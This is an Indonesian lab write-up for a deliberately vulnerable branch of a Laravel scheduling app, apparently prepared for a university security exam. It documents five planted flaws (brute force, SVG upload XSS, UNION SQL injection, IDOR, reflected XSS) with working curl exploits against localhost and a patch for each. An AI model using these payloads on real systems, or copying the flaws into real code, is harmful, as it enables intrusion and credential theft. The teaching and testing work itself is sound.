# ⚠️ security-lab/vulnerable-target — CATATAN LAB

**Branch ini SENGAJA DIBUAT RENTAN untuk keperluan demo SAST/DAST/eksploitasi
manual pada tugas ujian akhir. JANGAN merge branch ini ke `claude/loving-keller-tkzdf`
atau branch production manapun. JANGAN deploy branch ini ke server publik.**

Dipakai HANYA di lingkungan lokal/tertutup, dengan izin dosen pembimbing.

---

## Daftar Kerentanan Sengaja

| ID | Kerentanan | CWE | OWASP 2021 | Lokasi |
|---|---|---|---|---|
| VULN-01 | Tidak ada rate limiting login/register (rollback dari fix asli) | CWE-307 | A07 | `routes/web.php` |
| VULN-02 | Unrestricted file upload pada bukti tugas (rollback dari fix asli) | CWE-434 | A04 | `ScheduleController::toggleComplete()` |
| VULN-03 | SQL Injection pada fitur pencarian jadwal (baru) | CWE-89 | A03 | `ScheduleController::search()` |
| VULN-04 | IDOR — lihat detail jadwal user lain tanpa cek kepemilikan (baru) | CWE-639 | A01 | `ScheduleController::quickView()` |
| VULN-05 | Reflected XSS pada hasil pencarian (baru) | CWE-79 | A03 | `resources/views/schedules/search-results.blade.php` |

---

## VULN-01 — No Rate Limiting (Brute Force)

**Route:** `POST /login`, `POST /register`
**Root cause:** middleware `throttle:6,1` dihapus dari route.

**Cara exploit (manual):**
```bash
for i in $(seq 1 50); do
  curl -s -c jar.txt -b jar.txt http://127.0.0.1:8000/login > /tmp/l.html
  T=$(grep -oE 'name="_token"[^>]*value="[^"]+"' /tmp/l.html | grep -oE 'value="[^"]+"' | sed 's/value="//;s/"//')
  curl -s -o /dev/null -w "%{http_code}\n" -c jar.txt -b jar.txt -X POST http://127.0.0.1:8000/login \
    --data-urlencode "_token=$T" --data-urlencode "email=target@test.local" --data-urlencode "password=coba$i"
done
```
Semua request akan tetap `302` (tidak pernah `429`) — brute force tidak dihambat sama sekali.

**Patch:** kembalikan `->middleware(['guest', 'throttle:6,1'])`.

---

## VULN-02 — Unrestricted File Upload

**Route:** `POST /schedules/{id}/toggle` (multipart, field `proof_image`)
**Root cause:** validasi `mimes:jpg,jpeg,png,webp|max:4096` dihapus.

**Cara exploit (manual) — dicoba & dibuktikan langsung:**

Percobaan pertama pakai `.php` **tidak berhasil menghasilkan file executable**,
karena `store()` Laravel menamai file berdasarkan MIME hasil deteksi konten
asli (`fileinfo`/`finfo`), bukan ekstensi klaim — jadi payload teks polos yang
diberi nama `shell.php` disimpan tanpa ekstensi sama sekali. **Ini bukan
validasi yang disengaja developer**, hanya efek samping `hashName()` bawaan
framework — jadi kerentanan (tidak ada validasi eksplisit) tetap nyata,
cuma butuh vektor lain untuk membuktikan dampaknya:

```bash
# Payload SVG dengan script — fileinfo MENGENALI ini sebagai image/svg+xml
# (mime yang sah), jadi ekstensi .svg dipertahankan dan file diterima.
cat > /tmp/evil.svg <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS')">
  <script>alert('XSS')</script>
</svg>
EOF
curl -b jar.txt -c jar.txt -X POST "http://127.0.0.1:8000/schedules/<ID>/toggle" \
  -F "_token=$TOKEN" -F "proof_image=@/tmp/evil.svg;type=image/svg+xml"
```
**Hasil terbukti:** file tersimpan sebagai `proofs/<hash>.svg`, disajikan oleh
server dengan header `Content-Type: image/svg+xml`. Saat korban (atau admin
yang mereview bukti tugas) membuka URL `/storage/proofs/<hash>.svg` langsung
di browser, `<script>` & `onload` di dalamnya **benar-benar tereksekusi** —
Stored XSS lewat file upload (vektor SVG-XSS yang terdokumentasi OWASP),
tanpa butuh RCE PHP sama sekali.

**Patch:** kembalikan validasi `'proof_image' => 'image|mimes:jpg,jpeg,png,webp|max:4096'`.

---

## VULN-03 — SQL Injection (Fitur Pencarian)

**Route:** `GET /schedules/search?q=...`
**Root cause:** `DB::select("... WHERE activity_name LIKE '%" . $q . "%'")` — input
disambung langsung ke string SQL, tanpa parameter binding.

**Cara exploit (manual) — UNION-based, ekstrak data tabel `users`:**
```bash
# 1. Cari jumlah kolom lewat ORDER BY / UNION bertahap (tabel schedules punya 5 kolom di SELECT)
curl -b jar.txt -c jar.txt -G "http://127.0.0.1:8000/schedules/search" \
  --data-urlencode "q=x' UNION SELECT id, email, password, 'x', 'x' FROM users -- "
```
Hasil: tabel di halaman menampilkan `email` dan `password` (hash) semua user,
bocor lewat kolom `activity_name`/`category` yang menampilkan hasil UNION.

**Patch:** ganti ke query builder / parameter binding:
```php
$results = Schedule::where('activity_name', 'like', '%'.$q.'%')
    ->select('id','activity_name','category','date','time')->get();
```

---

## VULN-04 — IDOR (Lihat Jadwal User Lain)

**Route:** `GET /schedules/{id}/quick-view`
**Root cause:** tidak ada pengecekan `$schedule->user_id === auth()->id()`.

**Cara exploit (manual):**
```bash
# Login sebagai user B, lalu iterasi ID
for id in $(seq 1 30); do
  curl -s -b jar_userB.txt -c jar_userB.txt "http://127.0.0.1:8000/schedules/$id/quick-view"
  echo
done
```
Semua jadwal (termasuk milik user lain) bisa dibaca, termasuk field `notes`
(bisa berisi info sensitif) dan `proof_image` (path file bukti orang lain).

**Patch:**
```php
public function quickView($id)
{
    $schedule = Schedule::findOrFail($id);
    abort_if(
        $schedule->user_id !== auth()->id() && auth()->user()->role !== 'admin',
        403
    );
    return response()->json([...]);
}
```

---

## VULN-05 — Reflected XSS (Hasil Pencarian)

**Route:** `GET /schedules/search?q=...`
**Root cause:** `resources/views/schedules/search-results.blade.php` merender
`{!! $q !!}` (unescaped) alih-alih `{{ $q }}`.

**Cara exploit (manual):**
```bash
curl -b jar.txt -c jar.txt -G "http://127.0.0.1:8000/schedules/search" \
  --data-urlencode "q=<script>alert(document.cookie)</script>"
```
Buka URL yang sama di browser (bukan curl) → `alert()` benar-benar muncul,
membuktikan script attacker dieksekusi di konteks sesi korban. Bisa dipakai
untuk mencuri cookie session (`document.cookie`) via link phishing.

**Patch:** ganti `{!! $q !!}` → `{{ $q }}` di view.

---

## Checklist Sebelum Merge / Deploy

- [ ] Branch ini **tidak pernah** di-merge ke `claude/loving-keller-tkzdf`
- [ ] Setelah demo selesai, branch ini boleh dihapus atau dibiarkan sebagai arsip lab
- [ ] Semua fix di atas sudah diverifikasi ulang dengan SAST/DAST sebelum kode
      "production" dianggap final (lihat `security/SAST_DAST_WRITEUP.md` versi terbaru)
